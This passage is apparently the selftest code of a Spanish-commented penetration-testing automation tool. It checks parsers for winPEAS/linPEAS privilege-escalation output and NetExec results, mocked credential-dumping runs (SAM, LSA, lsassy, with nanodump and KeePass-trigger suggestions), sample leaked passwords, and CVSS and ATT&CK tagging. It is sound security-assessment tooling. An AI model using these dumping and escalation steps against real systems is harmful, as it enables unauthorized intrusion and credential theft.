                                   "dll": "C:\\Program Files\\Acme Tools (Users [AllAccess])"}, _wsf["services"][0]
    assert _wsf["services"][1]["modify"] == "AllAccess" and _wsf["path_dirs"] == [("C:\\Tools\\bin", "Authenticated Users [WriteData/CreateFiles]")]
    assert _is_winpeas_dump(_wpe) and _is_winpeas_dump("ÉÍÍÍÍÍÍÍÍÍÍ¹ Interesting Services -non Microsoft-\n")   # cabecera rota por la codepage
    assert not _is_winpeas_dump("SERVICE_NAME: x\n        BINARY_PATH_NAME   : C:\\Program Files\\A B\\s.exe\n")
    _wpe_res = _winpeas_findings(_wpe)
    _wpe_f = _wpe_res["findings"]
    assert any(sv == "critica" and "«SeImpersonatePrivilege» habilitado" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "critica" and "«SeBackupPrivilege» en el token (deshabilitado" in t for sv, t in _wpe_f), _wpe_f
    assert not any("SeChangeNotifyPrivilege" in t for _s, t in _wpe_f)
    assert any(sv == "critica" and "AlwaysInstallElevated habilitado en HKLM y HKCU" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "critica" and "AutoLogon" in t and "CORP\\svc_kiosk:K10sk!2024" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "critica" and "servicio «VulnSvc» MODIFICABLE" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "critica" and "servicio «OtherSvc» MODIFICABLE" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "critica" and "BINARIO del servicio «VulnSvc» es escribible" in t for sv, t in _wpe_f), _wpe_f
    assert any(sv == "alta" and "carpeta del PATH escribible — C:\\Tools\\bin" in t for sv, t in _wpe_f), _wpe_f
    _wpe_unq = [t for _s, t in _wpe_f if "SIN comillas" in t]
    assert _wpe_unq == ["privesc Windows: ruta de servicio SIN comillas con espacios — C:\\Program Files\\Acme Tools\\svc.exe"], _wpe_unq   # ni OkSvc (entrecomillado) ni el PROCESO vmtoolsd
    assert not any("StartOnly" in t or "OkSvc" in t or "vmtoolsd" in t for _s, t in _wpe_f), _wpe_f
    assert any(n.startswith('sc qc "VulnSvc"') for n in _wpe_res["next"]), _wpe_res["next"]
    # Un pegado suelto de 'sc qc' (sin cabeceras de winPEAS) sigue usando el barrido genérico.
    assert any("SIN comillas" in t for _s, t in _winpeas_findings("BINARY_PATH_NAME : C:\\Program Files\\Some Dir\\svc.exe\n")["findings"])
    # 'whoami /groups': grupos privilegiados por SID fijo; Administrators 'deny only' = token filtrado por UAC.
    _wg = _win_group_findings("BUILTIN\\Administrators                     Alias            S-1-5-32-544 Group used for deny only\n"
                              "BUILTIN\\Backup Operators                   Alias            S-1-5-32-551 Mandatory group, Enabled by default, Enabled group\n"
                              "BUILTIN\\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group\n"
                              "    Identity: S-1-5-32-551 mencionado fuera de la tabla\n")
    assert [sv for sv, _t in _wg] == ["media", "alta"] and "FILTRADO por UAC" in _wg[0][1] and "«Backup Operators»" in _wg[1][1], _wg
    # Volcado guardado desde PowerShell 5 (UTF-16LE con BOM), UTF-16 sin BOM, UTF-8 con BOM y normal.
    assert _decode_dump_bytes(_wpe.encode("utf-16")) == _wpe
    assert _decode_dump_bytes(_wpe.encode("utf-16-le")) == _wpe
    assert _decode_dump_bytes(b"\xef\xbb\xbf" + _wpe.encode("utf-8")) == _wpe and _decode_dump_bytes(_wpe.encode("utf-8")) == _wpe
    assert _decode_dump_bytes(b"") == "" and _decode_dump_bytes(None) == ""
    assert any("«SeImpersonatePrivilege» habilitado" in t for _s, t in _winpeas_findings(_decode_dump_bytes(_wpe.encode("utf-16")))["findings"])

    # ── --linpeas: señales nuevas, todas sobre líneas de formato fijo (sudo -V, 'ls -l',
    # /etc/exports, crontab, linux-exploit-suggester) + la marca rojo/amarillo de linPEAS.
    assert _sudo_ver_key("1.8.31p2") == (1, 8, 31, 2) and _sudo_ver_key("1.9.5") == (1, 9, 5, 0) and _sudo_ver_key("x") is None
    assert _sudo_version_cves("Sudo version 1.8.31\n") == ("1.8.31", [("CVE-2021-3156", "Baron Samedit")])
    assert _sudo_version_cves("Sudo version 1.9.5p2\n") == ("1.9.5p2", [])                       # ya parcheada
    assert _sudo_version_cves("Sudo version 1.9.16p2\n")[1] == [("CVE-2025-32463", "opción --chroot")]
    assert _sudo_version_cves("Sudo version 1.9.17p1\n")[1] == []
    assert [c for c, _n in _sudo_version_cves("Sudo version 1.8.21p2\n    (ALL, !root) /bin/bash\n")[1]] == ["CVE-2021-3156", "CVE-2019-14287"]
    assert _sudo_version_cves("sin versión\n") == (None, [])
    _lpe = "\n".join([
        "  \x1b[1;31;103mRED/YELLOW\x1b[0m: 95% a PE vector",
        "Sudo version 1.8.31",
        "Matching Defaults entries for bob on host:",
        "    env_reset, env_keep+=LD_PRELOAD, secure_path=/usr/sbin\\:/usr/bin",
        "User bob may run the following commands on host:",
        "    (root) NOPASSWD: /usr/bin/find",
        "-rw-r--rw- 1 root root 1843 Jan  1  2024 /etc/passwd",
        "-rw-r--r-- 1 root shadow 1200 Jan  1  2024 /etc/shadow",
        "-r--r----- 1 root root 755 Jan  1  2024 /etc/sudoers",
        "srw-rw-rw- 1 root docker 0 Jan  1 10:00 /var/run/docker.sock",
        "/srv/share 10.0.0.0/24(rw,sync,no_root_squash)",
        "*/5 * * * * root /opt/scripts/backup.sh",
        "17 *\t* * *\troot    cd / && run-parts --report /etc/cron.hourly",
        "[+] [CVE-2021-4034] PwnKit",
        "",
        "   Details: https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt",
        "   Exposure: highly probable",
        "   Tags: [ ubuntu=20.04 ]",
        "",
        "[+] [CVE-2017-5618] setuid screen v4.5.0 LPE",
        "",
        "   Details: https://seclists.org/oss-sec/2017/q1/184",
        "   Exposure: less probable",
        "",
        "-rwsr-xr-x 1 root root 31032 Jan  1  2024 \x1b[1;31;103m/usr/bin/pkexec\x1b[0m",
        ""])
    assert _linpeas_pe_marks(_lpe) == ["/usr/bin/pkexec"] and _linpeas_pe_marks("sin color") == []
    _lpp = _linux_perm_findings(_ANSI_RE.sub("", _lpe))
    assert [sv for sv, _t, _c in _lpp] == ["critica", "alta", "critica", "alta", "media"], _lpp
    assert "/etc/passwd escribible" in _lpp[0][1] and "/etc/shadow legible" in _lpp[1][1] and "docker.sock" in _lpp[2][1]
    assert "«/srv/share»" in _lpp[3][1] and "«/opt/scripts/backup.sh»" in _lpp[4][1] and "sudoers" not in str(_lpp)
    _lpe_f = _linpeas_findings(_lpe)["findings"]
    assert any(sv == "alta" and "sudo conserva LD_PRELOAD" in t for sv, t in _lpe_f), _lpe_f
    assert any(sv == "media" and "sudo 1.8.31" in t and "CVE-2021-3156" in t and "retroportan" in t for sv, t in _lpe_f), _lpe_f
    assert any(sv == "alta" and "CVE-2021-4034" in t and "CVE-2017-5618" not in t for sv, t in _lpe_f), _lpe_f   # 'less probable' fuera
    assert any(sv == "alta" and "95% vector" in t and "/usr/bin/pkexec" in t for sv, t in _lpe_f), _lpe_f
    assert any(sv == "critica" and "/etc/passwd escribible" in t for sv, t in _lpe_f), _lpe_f
    assert any("NOPASSWD" in t and "find" in t for _s, t in _lpe_f), _lpe_f                       # lo de antes sigue saliendo

    # enum_cve
    _cve_out = (_nxl("enum_cve", "CVE-2021-34527 - PrintNightmare - Vulnerable") + "\n"
                + _nxl("enum_cve", "CVE-2022-26925 - PetitPotam-like - Vulnerable") + "\n")
    _cves = _parse_enum_cve(_cve_out)
    assert ("CVE-2021-34527", "Vulnerable") in _cves and ("CVE-2022-26925", "Vulnerable") in _cves

    # dump-computers / get-info-users / get-userPassword / subnets
    # dump-computers (v1.5.1): f"{dNSHostName} ({operatingSystem})" — sin IP
    assert _parse_dump_computers(_nxl("dump-computers", "[+] Found the following computers:", "389") + "\n"
                                 + _nxl("dump-computers", "DC01.htb.local (Windows Server 2022)", "389") + "\n"
                                 + _nxl("dump-computers", "WS01.htb.local (Windows 10)", "389")) == [
        ("DC01.htb.local", "", "Windows Server 2022"),
        ("WS01.htb.local", "", "Windows 10"),
    ]
    assert _parse_get_info_users(_nxl("get-info-users", "User: admin                Info: password=Welcome1 (old)", "389")) \
        == [("admin", "password=Welcome1 (old)")]
    assert _parse_get_user_password(_nxl("get-userPassword", "User: svc_legacy userPassword: SuperSecret!", "389")) \
        == [("svc_legacy", "SuperSecret!")]
    _sites, _snets = _parse_subnets(_nxl("subnets", 'Site "HQ" (Subnet:10.0.0.0/24) (description:"HQ Site")', "389"))
    assert "HQ" in _sites and "10.0.0.0/24" in _snets

    # enum_ca con ESC8
    _ca_out = "\n".join([_nxl("enum_ca", "Active Directory Certificate Services Found."),
                         _nxl("enum_ca", "http://ca01/certsrv/certfnsh.asp"),
                         _nxl("enum_ca", "Web enrollment found on HTTP (ESC8).")])
    _ca = _parse_enum_ca(_ca_out)
    assert _ca["found"] and _ca["esc8"] and "http://ca01/certsrv/certfnsh.asp" in _ca["urls"]

    # ioxidresolver
    # ioxidresolver: el módulo imprime la dirección CON el NUL final del NDR
    assert _parse_ioxidresolver(_nxl("ioxidresolver", "Address: 192.168.99.5\x00") + "\n"
                                + _nxl("ioxidresolver", "Address: 10.0.5.1\x00")) == ["192.168.99.5", "10.0.5.1"]

    # MSSQL (v1.5.1): enum_logins = tabla; enum_impersonate/enum_links = '[+] cabecera' + '[*]   - item'
    _dagrp = "CORP\\Domain Admins"
    _el_out = "\n".join([
        _nxl("enum_logins", "[*] Enumerated logins", "1433"),
        _nxl("enum_logins", f"{'Login Name':<35} {'Type':<15} Status", "1433"),
        _nxl("enum_logins", f"{'----------':<35} {'----':<15} ------", "1433"),
        _nxl("enum_logins", f"{'sa':<35} {'SQL User':<15} ENABLED", "1433"),
        _nxl("enum_logins", f"{_dagrp:<35} {'Windows Group':<15} ENABLED", "1433"),
        _nxl("enum_logins", f"{'cert_login':<35} {'Certificate Login':<15} DISABLED", "1433")])   # desborda la columna: 1 solo espacio
    _rows = _parse_enum_logins(_el_out)
    assert _rows == [("sa", "SQL User", "ENABLED"), ("CORP\\Domain Admins", "Windows Group", "ENABLED"),
                     ("cert_login", "Certificate Login", "DISABLED")], _rows
    # Formato v1.5.1 ('  - {user}'): solo grantee, target vacío.
    assert _parse_enum_impersonate(_nxl("enum_impersonate", "[+] Users with impersonation rights:", "1433") + "\n"
                                   + _nxl("enum_impersonate", "[*]   - dbo", "1433") + "\n"
                                   + _nxl("enum_impersonate", "[*]   - sql_admin", "1433")) == [("dbo", ""), ("sql_admin", "")]
    # Formato nxc actual ('  - {grantee} can impersonate: {target}'): pares grantee→target (antes salía corrupto).
    assert _parse_enum_impersonate(_nxl("enum_impersonate", "[+] Users with impersonation rights:", "1433") + "\n"
                                   + _nxl("enum_impersonate", "[*]   - sa can impersonate: dbo", "1433") + "\n"
                                   + _nxl("enum_impersonate", "[*]   - appuser can impersonate: sa", "1433")) == [("sa", "dbo"), ("appuser", "sa")]
    assert _parse_enum_impersonate(_nxl("enum_impersonate", "[-] No users with impersonation rights found.", "1433")) == []
    assert _parse_enum_links(_nxl("enum_links", "[+] Linked servers found:", "1433") + "\n"
                             + _nxl("enum_links", "[*]   - SQL01\\EXPRESS", "1433") + "\n"
                             + _nxl("enum_links", "[*]   - LINKED02", "1433") + "\n"
                             + _nxl("enum_links", "[*] Linked server: LINKED02", "1433") + "\n"
                             + _nxl("enum_links", "[*]   - Local login: sa", "1433") + "\n"
                             + _nxl("enum_links", "[*]   - Remote login: sa", "1433")) == ["SQL01\\EXPRESS", "LINKED02"]
    assert _parse_enum_links(_nxl("enum_links", "[-] No linked servers found.", "1433")) == []
    # mssql_cbt (solo rama de desarrollo de nxc): los 4 textos reales
    assert _parse_mssql_cbt(_nxl("mssql_cbt", "TLS not required: Channel Binding Token NOT REQUIRED", "1433")) is True
    assert _parse_mssql_cbt(_nxl("mssql_cbt", "Connection successful: Channel Binding Token NOT REQUIRED", "1433")) is True
    assert _parse_mssql_cbt(_nxl("mssql_cbt", "Connection failed: Channel Binding Token REQUIRED", "1433")) is False
    assert _parse_mssql_cbt(_nxl("mssql_cbt", "Local auth: CANNOT check Channel Binding Token configuration", "1433")) is None

    # Gating en _dump_sam_lsa: RunAsPPL enabled → sugiere nanodump/handlekatz/procdump como MANUAL
    _ppl_out_batched = _nxl("runasppl", "RunAsPPL enabled") + "\n"
    _real_nxc_bin_g, _real_rc_g = globals()["nxc_bin"], run_capture
    def _fake_ppl_run(cmd, timeout=None, quiet=False, **kw):
        if "--sam" in cmd: return 0, ""
        if "--lsa" in cmd: return 0, ""
        if "-M" in cmd and "lsassy" in cmd: return 0, ""
        if "-M" in cmd and "iis" in cmd: return 0, ""
        if "-M" in cmd and "gpp_autologin" in cmd: return 0, ""   # batched loot
        if "-M" in cmd and "runasppl" in cmd: return 0, _ppl_out_batched
        raise AssertionError(f"cmd inesperado: {cmd}")
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "NXC"), _fake_ppl_run
    try:
        _pres = _fp("reuse", "t", [445])
        _dump_sam_lsa(_pres, "NXC", "1.1.1.1", "bob", "x")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_g, _real_rc_g
    assert any(s == "media" and "RunAsPPL" in t and "nanodump" in t for s, t in _pres["findings"])
    _ppl_key = next(t for s, t in _pres["findings"] if "RunAsPPL" in t and "nanodump" in t)
    assert len(_pres.get("_cmd_for", {}).get(_ppl_key, [])) == 3   # nanodump / handlekatz / procdump

    # Gating KeePass: proceso corriendo → sugiere keepass_trigger como MANUAL
    _kp_batched = ('keepass_... 1.1.1.1 445 H Found process "KeePass.exe" with PID 999 (user admin)\n')
    def _fake_kp_run(cmd, timeout=None, quiet=False, **kw):
        if "--sam" in cmd: return 0, ""
        if "--lsa" in cmd: return 0, ""
        if "-M" in cmd and "lsassy" in cmd: return 0, ""
        if "-M" in cmd and "iis" in cmd: return 0, ""
        if "-M" in cmd and "gpp_autologin" in cmd: return 0, _kp_batched
        if "-M" in cmd and "runasppl" in cmd: return 0, ""
        raise AssertionError(f"cmd inesperado: {cmd}")
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "NXC"), _fake_kp_run
    try:
        _kres = _fp("reuse", "t", [445])
        _dump_sam_lsa(_kres, "NXC", "1.1.1.1", "bob", "x")
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin_g, _real_rc_g
    assert any(s == "critica" and "KeePass EN EJECUCIÓN" in t for s, t in _kres["findings"])
    _kp_key = next(t for s, t in _kres["findings"] if "KeePass EN EJECUCIÓN" in t)
    assert any("keepass_trigger" in c for c in _kres.get("_cmd_for", {}).get(_kp_key, []))

    # ── _is_nxc_cmd / _ensure_nxc_verbose: fiabilidad del parser (--verbose siempre a nxc) ────
    assert _is_nxc_cmd(["nxc", "smb", "1.2.3.4"]) is True
    assert _is_nxc_cmd(["netexec", "ldap", "1.2.3.4"]) is True
    assert _is_nxc_cmd(["crackmapexec", "smb", "1.2.3.4"]) is True
    assert _is_nxc_cmd(["/home/user/.local/bin/nxc", "smb", "x"]) is True   # basename, no solo el nombre pelado
    assert _is_nxc_cmd(["dig", "NS", "x"]) is False
    assert _is_nxc_cmd([]) is False
    assert _is_nxc_cmd(["FAKE_NXC", "smb", "x"]) is False   # a propósito: los mocks del selftest usan este nombre, NUNCA deben disparar esto
    _nv1 = ["nxc", "smb", "1.2.3.4", "-u", "a", "-p", "b"]
    _nv1_out = _ensure_nxc_verbose(_nv1)
    assert _nv1_out == _nv1 + ["--verbose"]
    assert _nv1 == ["nxc", "smb", "1.2.3.4", "-u", "a", "-p", "b"]   # NO muta la lista original
    assert _ensure_nxc_verbose(["nxc", "smb", "x", "--verbose"]) == ["nxc", "smb", "x", "--verbose"]   # no lo duplica
    assert _ensure_nxc_verbose(["nxc", "smb", "x", "--debug"]) == ["nxc", "smb", "x", "--debug"]        # respeta --debug explícito
    assert _ensure_nxc_verbose(["dig", "NS", "x"]) == ["dig", "NS", "x"]   # no-nxc: intacto

    # _strip_nxc_noise / _step: el --verbose forzado de arriba también saca el log INTERNO de
    # impacket (operador, run real: "sobre todo te he pasado el error de nxc" — el mismo bloque
    # de 'Creating SMBv1/SMBv3 connection' + el unpack roto repetido en cada llamada a nxc smb).
    # Fixture = texto REAL de un commands.log real (mismas líneas, mismo formato de RichHandler).
    _nxc_raw = (
        "[18:53:42] INFO     Socket info: host=192.168.1.234, hostname=192.168.1.234, "
        "kerberos=False, ipv6=False, link-local ipv6=False                                  "
        "connection.py:174\n"
        "           INFO     Creating SMBv1 connection to 192.168.1.234                             "
        "smb.py:555\n"
        "           INFO     Error creating SMBv1 connection to 192.168.1.234: ('unpack requires a "
        "buffer of 1 bytes', \"When unpacking field 'SecurityMode | <B | b''[:1]'\")                "
        "smb.py:581\n"
        "           INFO     Creating SMBv3 connection to 192.168.1.234                             "
        "smb.py:586\n"
        "SMB                      192.168.1.234   445    DISCOVER         [*] Unix - Samba "
        "(name:DISCOVER) (domain: ) (signing:True) (SMBv1:None) (Null Auth:True)\n"
        "SMB                      192.168.1.234   445    DISCOVER         [+]  \\guest: (Guest)\n"
        "SMB                      192.168.1.234   445    DISCOVER         [-] Error enumerating "
        "shares: STATUS_ACCESS_DENIED\n"
        # nxc --verbose: bloque 'Shares returned' con reprs de objetos que el RichHandler PARTE en
        # 3 líneas (solo la 1ª lleva 'smb.py:1390'; las otras dos se colaban al informe). Texto REAL
        # de un commands.log real (administrator.htb). Fixture sintético: concatena un escenario de
        # acceso denegado con otro de shares enumerados para ejercitar el scrubber en una pasada.
        "[22:54:19] INFO     Shares returned: [<impacket.dcerpc.v5.srvs.SHARE_INFO_1 object at "
        "0x736032b0f610>, <impacket.dcerpc.v5.srvs.SHARE_INFO_1 object at 0x736032b0f750>,          "
        "smb.py:1390\n"
        "                     <impacket.dcerpc.v5.srvs.SHARE_INFO_1 object at 0x736032b54770>, "
        "<impacket.dcerpc.v5.srvs.SHARE_INFO_1 object at 0x736032b548a0>, "
        "<impacket.dcerpc.v5.srvs.SHARE_INFO_1 object at\n"
        "                     0x736032dbf9b0>]\n"
        "SMB                      10.129.1.178    445    DC               [*] Enumerated shares\n"
        "SMB                      10.129.1.178    445    DC               Share           "
        "Permissions     Remark\n"
        "SMB                      10.129.1.178    445    DC               ADMIN$                      "
        "    Remote Admin"
    )
    _nxc_clean = _strip_nxc_noise("nxc smb 192.168.1.234 -u guest -p '' --shares --verbose", _nxc_raw)
    assert "connection.py:174" not in _nxc_clean and "smb.py:555" not in _nxc_clean
    assert "smb.py:581" not in _nxc_clean and "smb.py:586" not in _nxc_clean
    assert "[*] Unix - Samba" in _nxc_clean and "[+]  \\guest: (Guest)" in _nxc_clean
    # "[-] Error enumerating..." SÍ contiene la palabra 'Error', pero NO termina en '.py:NNN' —
    # es salida REAL del módulo (display()/success()/fail()), nunca se toca.
    assert "[-] Error enumerating shares: STATUS_ACCESS_DENIED" in _nxc_clean
    # Bloque 'Shares returned' envuelto por el RichHandler: NADA de los reprs sobrevive (ni la 1ª
    # línea cortada por smb.py:1390, ni las de continuación con '<... object at 0x...>', ni la cola
    # '0x...>]'), pero la tabla de shares de verdad (la que imprime display()) se queda entera.
    assert "smb.py:1390" not in _nxc_clean
    assert "object at 0x" not in _nxc_clean and "SHARE_INFO_1" not in _nxc_clean
    assert "0x736032dbf9b0>]" not in _nxc_clean
    assert "[*] Enumerated shares" in _nxc_clean
    assert "ADMIN$" in _nxc_clean and "Remote Admin" in _nxc_clean
    # Un comando que NO es nxc se queda intacto, aunque su salida por casualidad termine en algo.py:1
    assert _strip_nxc_noise("python3 script.py:1", "cualquier salida.py:1") == "cualquier salida.py:1"
    assert _strip_nxc_noise("nxc smb x", "") == ""   # sin salida: no revienta
    # Continuaciones del RichHandler (sangradas a la columna del mensaje, sin 'fichero.py:NNN') y
    # tracebacks: fuera las primeras, una sola línea los segundos. Formato real (nxc wmi, DC con
    # NTLM deshabilitado), incluidas las líneas en blanco rellenas a 80 columnas.
    _cont = " " * 20
    _nxc_tb = "\n".join([
        _cont + "hostname=10.129.232.130, kerberos=False,                    ",
        _cont + "ipv6=False, link-local ipv6=False                           ",
        _cont + "    Traceback (most recent call last)                       ",
        _cont + "  /usr/lib/python3/dist-packages/nxc/con                    ",
        " " * 80,
        _cont + "    174         self.logger.info(f\"Socke                    ",
        _cont + "    180         except Exception as e:                      ",
        _cont + "BufferTooShort: unpack requires a buffer of 2 bytes",
        _cont + "Error as e:",
        _cont + "UnicodeDecodeError: 'utf-8' codec can't decode byte",
        "WMI         10.129.232.130  135    DC               [-] voleur.htb\\: STATUS_NOT_SUPPORTED",
        "[-] Module GPP_PRIVILEGES is not supported for protocol wmi",
    ])
    _tb_clean = _strip_nxc_noise("/usr/bin/nxc wmi 10.129.232.130 -u '' -p ''", _nxc_tb)
    assert _tb_clean.split("\n") == [
        "[traceback de Python de nxc omitido: UnicodeDecodeError: 'utf-8' codec can't decode byte "
        "— completo en commands.log]",
        "WMI         10.129.232.130  135    DC               [-] voleur.htb\\: STATUS_NOT_SUPPORTED",
        "[-] Module GPP_PRIVILEGES is not supported for protocol wmi"], _tb_clean
    assert _strip_nxc_noise("nxc wmi x", _tb_clean) == _tb_clean   # idempotente (se reaplica al pintar)
    # Traceback PLANO de Python (nxc que revienta): se conserva la excepción y lo que venga después.
    _plain_tb = ("Traceback (most recent call last):\n  File \"/usr/bin/nxc\", line 8, in <module>\n"
                 "    sys.exit(main())\nKeyError: 'tunnel'\n[*] sigue vivo")
    assert _strip_nxc_noise("nxc smb x", _plain_tb) == (
        "[traceback de Python de nxc omitido: KeyError: 'tunnel' — completo en commands.log]\n[*] sigue vivo")
    # Un findings.json ANTIGUO (--resume) se limpia también al pintar.
    _old_h = _html_steps_raw([{"cmd": "nxc smb x -u '' -p ''", "ok": False, "note": "",
                              "output": _cont + "ipv6=False, link-local ipv6=False\nSMB  1.1.1.1  445  DC  [-] no"}])
    assert "link-local" not in _old_h and "[-] no" in _old_h, _old_h

    # _step() ya aplica el filtro solo — el informe nunca ve el log interno, commands.log (ver
    # _log_nxc_output, aparte) sigue completo porque usa la salida CRUDA, no la de _step().
    _nres_noise = _fp("smb", "SMB", [445])
    _step(_nres_noise, "nxc smb 192.168.1.234 -u '' -p '' --shares", True, _nxc_raw)
    assert "connection.py:174" not in _nres_noise["steps"][0]["output"]
    assert "[*] Unix - Samba" in _nres_noise["steps"][0]["output"]

    # ── run_capture REAL (sin mockear): --verbose llega de verdad al subproceso, su salida
    # cruda queda en commands.log (nunca a pantalla salvo VERBOSE), y --verbose/-v de palantir
    # hace el eco en vivo. Script de mentira cuyo basename es EXACTAMENTE 'nxc' (ruta absoluta:
    # subprocess no busca en PATH) para que _is_nxc_cmd lo reconozca igual que al binario real.
    import stat as _stat_mod
    _vdir = Path(tempfile.mkdtemp())
    _fake_nxc_path = _vdir / "nxc"
    _fake_nxc_path.write_text("#!/bin/sh\necho \"ARGS:$*\"\n", encoding="utf-8")
    _fake_nxc_path.chmod(_fake_nxc_path.stat().st_mode | _stat_mod.S_IEXEC)
    _fake_other_path = _vdir / "notnxc"
    _fake_other_path.write_text("#!/bin/sh\necho \"other output\"\n", encoding="utf-8")
    _fake_other_path.chmod(_fake_other_path.stat().st_mode | _stat_mod.S_IEXEC)
    _log_path = _vdir / "commands.log"
    _real_log_path = _commands_log()
    _set_commands_log(str(_log_path))
    try:
        _rc_v, _out_v = run_capture([str(_fake_nxc_path), "smb", "1.2.3.4"], quiet=True)
    finally:
        _set_commands_log(_real_log_path)
    assert _rc_v == 0
    assert "ARGS:smb 1.2.3.4 --verbose" in _out_v   # el subproceso REAL recibió --verbose (no solo en Python)
    _logged = _log_path.read_text(encoding="utf-8")
    assert "» ARGS:smb 1.2.3.4 --verbose" in _logged   # la salida cruda de nxc SÍ queda en commands.log

    # quiet=True + VERBOSE=False (modo normal): nada a pantalla.
    import contextlib as _cl_v
    import io as _io_v
    _buf_v = _io_v.StringIO()
    _log_path2 = _vdir / "commands2.log"
    _set_commands_log(str(_log_path2))
    try:
        with _cl_v.redirect_stdout(_buf_v):
            run_capture([str(_fake_nxc_path), "smb", "1.2.3.4"], quiet=True)
    finally:
        _set_commands_log(_real_log_path)
    assert _buf_v.getvalue() == ""   # silencio total en pantalla

    # VERBOSE=True (palantir -v): eco en vivo del comando Y de la salida, aunque quiet=True.
    _real_verbose = globals()["VERBOSE"]
    globals()["VERBOSE"] = True
    _buf_v2 = _io_v.StringIO()
    _log_path3 = _vdir / "commands3.log"
    _set_commands_log(str(_log_path3))
    try:
        with _cl_v.redirect_stdout(_buf_v2):
            run_capture([str(_fake_nxc_path), "smb", "1.2.3.4"], quiet=True)
    finally:
        globals()["VERBOSE"] = _real_verbose
        _set_commands_log(_real_log_path)
    _printed_v2 = _buf_v2.getvalue()
    assert "$ " in _printed_v2 and str(_fake_nxc_path) in _printed_v2   # el comando crudo
    assert "ARGS:smb 1.2.3.4 --verbose" in _printed_v2                  # la salida cruda, en vivo

    # un comando NO-nxc (basename distinto) nunca recibe --verbose ni se vuelca a commands.log
    # por _log_nxc_output (sigue registrando la LÍNEA de comando, como siempre — eso no cambia).
    _log_path4 = _vdir / "commands4.log"
    _set_commands_log(str(_log_path4))
    try:
        _rc_o, _out_o = run_capture([str(_fake_other_path)], quiet=True)
    finally:
        _set_commands_log(_real_log_path)
    assert _out_o.strip() == "other output" and "--verbose" not in _out_o
    _logged4 = _log_path4.read_text(encoding="utf-8")
    assert "» other output" not in _logged4   # _log_nxc_output no se dispara para comandos ajenos a nxc

    # ═══════════════════════════ 2.10.0 — selftests (ideas minadas de adscan) ═══════════════════════════

    # CVSS v3.1 base desde vector: calcula el score EXACTO (FIRST §7.1) y mapea a severidad.
    assert _cvss_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") == (9.8, "critica")
    assert _cvss_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H") == (10.0, "critica")   # scope changed
    assert _cvss_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N") == (5.3, "media")       # OpenSSH userenum
    assert _cvss_base("CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H") == (7.2, "alta")        # PRTG (admin)
    assert _cvss_base("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N") == (7.5, "alta")        # ColdFusion LFI
    assert _cvss_base("basura") == (None, None) and _cvss_base("CVSS:3.1/AV:X") == (None, None)
    # Todo CVE con vector en _CVE_CVSS existe en _VERSION_CVES (no arrastrar CVSS de un CVE que no detectamos)
    # y su vector produce un score real (drift-lock).
    _cve_known = {t[3] for t in _VERSION_CVES}
    for _cve, _vec in _CVE_CVSS.items():
        assert _cve in _cve_known, f"_CVE_CVSS tiene {_cve} que no está en _VERSION_CVES"
        assert _cvss_base(_vec)[0] is not None, f"vector inválido para {_cve}"
    assert _cvss_tag("CVE-2019-0708") == " · CVSS 9.8" and _cvss_tag("CVE-0000-0000") == ""
    # _banner_cves lleva ahora el tag CVSS en los hits con vector conocido (BlueKeep lo tiene).
    _bk = _banner_cves("Microsoft Windows Server 2008 R2")
    assert _bk and _bk[0]["cve"] == "CVE-2019-0708" and _bk[0]["cvss"] == " · CVSS 9.8"

    # MITRE ATT&CK tagging: por patrón sobre el texto; conservador (un hallazgo benigno NO se etiqueta).
    _mt = _mitre_tags([("alta", "FTP 21: AS-REP roastable detectado"),
                       ("media", "Kerberoast vía GetUserSPNs"),
                       ("alta", "LLMNR/NBT-NS activo — Responder"),
                       ("info", "banner: nginx 1.25")])
    _mids = {t["id"] for t in _mt}
    assert "T1558.004" in _mids and "T1558.003" in _mids and "T1557.001" in _mids
    assert all(t["n"] >= 1 for t in _mt)
    # Bug real: la regla T1557 nunca casaba con el hallazgo 'media' standalone que SÍ debía cubrir
    # (el más común: cualquier SMB sin signing, no solo el crítico de relay reflexivo) — el texto
    # real de fp_smb es "SMB: signing NO requerido" (dos puntos tras SMB), y el regex exigía el
    # literal "SMB signing" sin ':' en medio.
    _t1557_media = _mitre_tags([("media", "SMB: signing NO requerido — superficie de NTLM relay: "
                                          "si además hay un primitivo de coacción expuesto...")])
    assert {t["id"] for t in _t1557_media} == {"T1557"}
    _t1557_crit = _mitre_tags([("critica", "SMB+MSRPC: relay REFLEXIVO viable — MS-RPRN/PrinterBug "
                                           "expuesto (MSRPC) + SMB signing no requerido (arriba): ...")])
    assert {t["id"] for t in _t1557_crit} == {"T1557"}
    assert _mitre_tags([("info", "puerto 80 abierto, nada relevante")]) == []   # sin firma → sin técnica
    # dedup: dos hallazgos de la misma técnica → una entrada con n=2
    _mt2 = _mitre_tags([("alta", "spray seguro"), ("alta", "password spraying planificado")])
    assert len(_mt2) == 1 and _mt2[0]["id"] == "T1110.003" and _mt2[0]["n"] == 2

    # ATT&CK Navigator: write_reports emite <base>/attack_navigator.json con el esquema de CAPA
    # (techniqueID/score/enabled), NO la forma propia de palantir — para cargarlo directo en el
    # Navigator oficial. gradient.maxValue sale del dato (si fuese 0==min, el heatmap daría NaN).
    _nav_svc = [{"port": 445, "proto": "tcp", "name": "microsoft-ds", "product": "", "version": "",
                 "extrainfo": "", "banner": "", "scripts": {}, "state": "open"}]
    with tempfile.TemporaryDirectory() as _nav_root:
        _nav_dir = Path(_nav_root)   # write_reports usa su 1er arg COMO base (no base/ip)
        _real_af = globals()["_all_findings"]
        try:
            globals()["_all_findings"] = lambda *a, **k: [("alta", "LLMNR/NBT-NS activo — Responder"),
                                                          ("media", "Kerberoast vía GetUserSPNs"),
                                                          ("media", "otro Kerberoast con GetUserSPNs")]
